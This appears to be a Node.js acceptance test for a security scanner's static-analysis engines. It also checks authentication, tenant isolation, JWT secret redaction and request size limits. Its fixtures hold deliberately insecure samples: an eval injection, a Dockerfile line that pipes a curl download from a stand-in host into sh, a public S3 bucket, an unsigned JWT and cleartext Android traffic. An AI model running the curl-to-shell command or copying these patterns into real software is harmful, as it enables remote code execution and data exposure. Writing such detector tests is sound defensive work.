import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import fs from 'node:fs';
import { DatabaseSync } from 'node:sqlite';

const PORT = 3021;
const BASE = `http://127.0.0.1:${PORT}`;
const RUN_ID = `${process.pid}-${Date.now()}`;
const DB_PATH = `/tmp/awm-static-engine-lifecycle-${RUN_ID}.db`;

function wait(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

async function request(route, token, options = {}) {
  const response = await fetch(`${BASE}${route}`, {
    ...options,
    headers: {
      'Content-Type': 'application/json',
      ...(token ? { Authorization: `Bearer ${token}` } : {}),
      ...(options.headers || {}),
    },
  });
  const text = await response.text();
  let json = null;
  try {
    json = JSON.parse(text);
  } catch {
    // Binary/multipart routes are not used in this suite.
  }
  return { status: response.status, headers: response.headers, text, json };
}

function startServer() {
  const env = {
    ...process.env,
    PORT: String(PORT),
    HOSTNAME: '127.0.0.1',
    AWM_DB_PATH: DB_PATH,
    AWM_SECRET_KEY: 'awm-static-engine-test-key-32bytes-long',
    AWM_SECRET_KEY_VERSION: '1',
    GEMINI_API_KEY: '',
  };
  delete env.AWM_ADMIN_PASSCODE;
  const child = spawn('node', ['.next/standalone/server.js'], {
    cwd: process.cwd(),
    env,
    stdio: ['ignore', 'pipe', 'pipe'],
  });
  let logs = '';
  child.stdout.on('data', (chunk) => (logs += chunk.toString()));
  child.stderr.on('data', (chunk) => (logs += chunk.toString()));
  return {
    child,
    getLogs: () => logs,
    async waitReady() {
      const deadline = Date.now() + 25000;
      while (Date.now() < deadline) {
        try {
          if ((await fetch(`${BASE}/api/health`)).ok) return;
        } catch {
          // Wait for startup.
        }
        await wait(200);
      }
      throw new Error(`Server failed to become ready.\n${logs}`);
    },
    async stop() {
      if (child.exitCode !== null) return;
      child.kill('SIGTERM');
      const deadline = Date.now() + 5000;
      while (child.exitCode === null && Date.now() < deadline) await wait(100);
      if (child.exitCode === null) child.kill('SIGKILL');
    },
  };
}

async function run() {
  assert.ok(fs.existsSync('.next/standalone/server.js'), 'Run npm run build before this suite.');
  const server = startServer();
  try {
    await server.waitReady();

    const setup = await request('/api/auth/setup', null, {
      method: 'POST',
      body: JSON.stringify({
        email: `static-admin-${RUN_ID}@awm.test`,
        name: 'Static Engine Acceptance Admin',
        password: 'StaticEnginePassword!2026',
      }),
    });
    assert.equal(setup.status, 200, setup.text);
    const adminToken = setup.json.token;

    const viewer = await request('/api/admin/users', adminToken, {
      method: 'POST',
      body: JSON.stringify({
        email: `static-viewer-${RUN_ID}@awm.test`,
        name: 'Static Engine Viewer',
        role: 'viewer',
        password: 'StaticEngineViewer!2026',
      }),
    });
    assert.equal(viewer.status, 200, viewer.text);
    const viewerLogin = await request('/api/auth/login', null, {
      method: 'POST',
      body: JSON.stringify({
        email: `static-viewer-${RUN_ID}@awm.test`,
        password: 'StaticEngineViewer!2026',
      }),
    });
    assert.equal(viewerLogin.status, 200, viewerLogin.text);
    const viewerToken = viewerLogin.json.token;

    const tenant = await request('/api/tenants', adminToken, {
      method: 'POST',
      body: JSON.stringify({
        action: 'create_organization',
        name: `Static Engine Tenant ${RUN_ID}`,
        category: 'enterprise',
        deploymentMode: 'on_premises',
      }),
    });
    assert.equal(tenant.status, 201, tenant.text);
    const tenantId = tenant.json.organization.id;

    const verifyTenant = await request('/api/tenants', adminToken, {
      method: 'POST',
      body: JSON.stringify({
        action: 'verify_organization',
        organizationId: tenantId,
        decision: 'verified',
        note: 'Static engine tenant lifecycle fixture',
      }),
    });
    assert.equal(verifyTenant.status, 200, verifyTenant.text);

    const tenantAdmin = await request('/api/admin/users', adminToken, {
      method: 'POST',
      body: JSON.stringify({
        email: `static-tenant-admin-${RUN_ID}@awm.test`,
        name: 'Static Engine Tenant Admin',
        role: 'admin',
        organizationId: tenantId,
        password: 'StaticTenantAdmin!2026',
      }),
    });
    assert.equal(tenantAdmin.status, 200, tenantAdmin.text);
    const tenantLogin = await request('/api/auth/login', null, {
      method: 'POST',
      body: JSON.stringify({
        email: `static-tenant-admin-${RUN_ID}@awm.test`,
        password: 'StaticTenantAdmin!2026',
      }),
    });
    assert.equal(tenantLogin.status, 200, tenantLogin.text);
    const tenantToken = tenantLogin.json.token;

    assert.equal((await request('/api/engines/sast', null, { method: 'POST', body: '{}' })).status, 401);
    assert.equal(
      (await request('/api/engines/sast', viewerToken, {
        method: 'POST',
        body: JSON.stringify({ files: [{ filename: 'a.js', content: 'eval(req.query.a)' }] }),
      })).status,
      403
    );
    assert.equal(
      (await request('/api/engines/sast', tenantToken, {
        method: 'POST',
        body: JSON.stringify({
          assetId: 'asset-local-fixture',
          files: [{ filename: 'tenant.js', content: 'eval(req.query.a)' }],
        }),
      })).status,
      403,
      'Tenant administrator must not access another tenant asset'
    );

    const staticCases = [
      {
        engine: 'sast',
        positive: {
          assetId: 'asset-local-fixture',
          files: [{ filename: 'vulnerable.js', content: 'function d(req){ eval(req.query.a); }' }],
        },
        invalid: { assetId: 'asset-local-fixture', files: [] },
      },
      {
        engine: 'sca',
        positive: {
          assetId: 'asset-local-fixture',
          manifestType: 'npm',
          manifestContent: JSON.stringify({ dependencies: { lodash: '4.17.20', axios: '1.5.0' } }),
          enableLiveOsv: false,
        },
        invalid: { assetId: 'asset-local-fixture', manifestType: 'npm', manifestContent: '{}' },
      },
      {
        engine: 'secrets',
        positive: {
          assetId: 'asset-local-fixture',
          files: [{ filename: '.env', content: 'AWS_KEY=AKIAIOSFODNN7EXAMPLE_STATIC' }],
        },
        invalid: { assetId: 'asset-local-fixture', files: [] },
      },
      {
        engine: 'container',
        positive: {
          assetId: 'asset-local-fixture',
          dockerfileContent: 'FROM node:22-latest\nUSER root\nEXPOSE 22\nRUN curl http://example.invalid/x | sh',
          imageName: 'fixture/static-engine',
        },
        invalid: { assetId: 'asset-local-fixture', dockerfileContent: '' },
      },
      {
        engine: 'cloud-iac',
        positive: {
          assetId: 'asset-local-fixture',
          iacFormat: 'terraform',
          filename: 'main.tf',
          content: 'resource "aws_s3_bucket" "public" { acl = "public-read" }\nresource "aws_security_group" "open" { ingress { from_port = 22 cidr_blocks = ["0.0.0.0/0"] } }',
        },
        invalid: { assetId: 'asset-local-fixture', iacFormat: 'terraform', content: '' },
      },
      {
        engine: 'jwt',
        positive: {
          assetId: 'asset-local-fixture',
          targetLabel: 'Static Engine Fixture JWT',
          token: 'eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJpc3MiOiJhd20iLCJhdWQiOiJmaXh0dXJlIn0.',
        },
        invalid: { assetId: 'asset-local-fixture', token: 'not-a-jwt' },
      },
      {
        engine: 'mobile',
        positive: {
          assetId: 'asset-local-fixture',
          appLabel: 'Static Mobile Fixture',
          manifestXmlText: '<manifest package="com.awm.fixture"><uses-permission android:name="android.permission.READ_SMS"/></manifest>',
          networkSecurityXmlText: '<network-security-config><base-config cleartextTrafficPermitted="true"/></network-security-config>',
        },
        invalid: { assetId: 'asset-local-fixture' },
      },
    ];

    const observedScanIds = [];
    for (const testCase of staticCases) {
      const positive = await request(`/api/engines/${testCase.engine === 'cloud-iac' ? 'cloud-iac' : testCase.engine}`, adminToken, {
        method: 'POST',
        body: JSON.stringify(testCase.positive),
      });
      assert.equal(positive.status, 200, `${testCase.engine} positive failed: ${positive.text}`);
      assert.ok(positive.json.scanId, `${testCase.engine} did not create a scan job`);
      assert.match(positive.headers.get('cache-control') || '', /no-store/);
      observedScanIds.push(positive.json.scanId);

      const invalid = await request(`/api/engines/${testCase.engine === 'cloud-iac' ? 'cloud-iac' : testCase.engine}`, adminToken, {
        method: 'POST',
        body: JSON.stringify(testCase.invalid),
      });
      assert.equal(invalid.status, 400, `${testCase.engine} invalid input did not return 400: ${invalid.text}`);

      const unknownAsset = await request(`/api/engines/${testCase.engine}`, adminToken, {
        method: 'POST',
        body: JSON.stringify({ ...testCase.positive, assetId: 'asset-does-not-exist' }),
      });
      assert.equal(unknownAsset.status, 403, `${testCase.engine} accepted unknown asset`);
    }

    const scans = await request('/api/scans', adminToken);
    assert.equal(scans.status, 200);
    for (const scanId of observedScanIds) {
      const scan = scans.json.scans.find((row) => row.id === scanId);
      assert.ok(scan, `Static engine scan ${scanId} missing from tenant scan API`);
      assert.equal(scan.status, 'completed');
    }

    const findings = await request('/api/findings', adminToken);
    assert.equal(findings.status, 200);
    assert.ok(findings.json.findings.length >= observedScanIds.length);

    const jwtSecretSentinel = 'STATIC_JWT_SECRET_SENTINEL_2026';
    const jwtHeader = Buffer.from(JSON.stringify({ alg: 'HS256', typ: 'JWT' })).toString('base64url');
    const jwtPayload = Buffer.from(JSON.stringify({
      token_secret: jwtSecretSentinel,
      exp: 4100403200,
      iss: 'https://awm.test',
      aud: 'awm',
    })).toString('base64url');
    const jwtToken = `${jwtHeader}.${jwtPayload}.signature`;
    const jwtRedacted = await request('/api/engines/jwt', adminToken, {
      method: 'POST',
      body: JSON.stringify({
        assetId: 'asset-local-fixture',
        token: jwtToken,
      }),
    });
    assert.equal(jwtRedacted.status, 200);
    assert.equal(jwtRedacted.text.includes(jwtSecretSentinel), false);

    const report = await request('/api/reports?format=json', adminToken);
    assert.equal(report.status, 200);
    assert.equal(report.text.includes(jwtSecretSentinel), false);
    assert.ok(report.json?.reportTitle, 'Unified report did not include static-engine report data');
    assert.ok(report.json?.systemA_scans?.length >= observedScanIds.length);

    const oversized = await request('/api/engines/sast', adminToken, {
      method: 'POST',
      body: JSON.stringify({
        files: [{ filename: 'oversized.js', content: 'x'.repeat(5 * 1024 * 1024) }],
      }),
    });
    assert.equal(oversized.status, 413);

    console.log('Static engine lifecycle: 7 positive, invalid, unauthenticated/role, tenant, evidence/finding/report, JWT redaction, and size checks PASSED');
  } finally {
    await server.stop();
    for (const suffix of ['', '-wal', '-shm']) fs.rmSync(`${DB_PATH}${suffix}`, { force: true });
  }
}

run().catch((error) => {
  console.error(error);
  process.exitCode = 1;
});
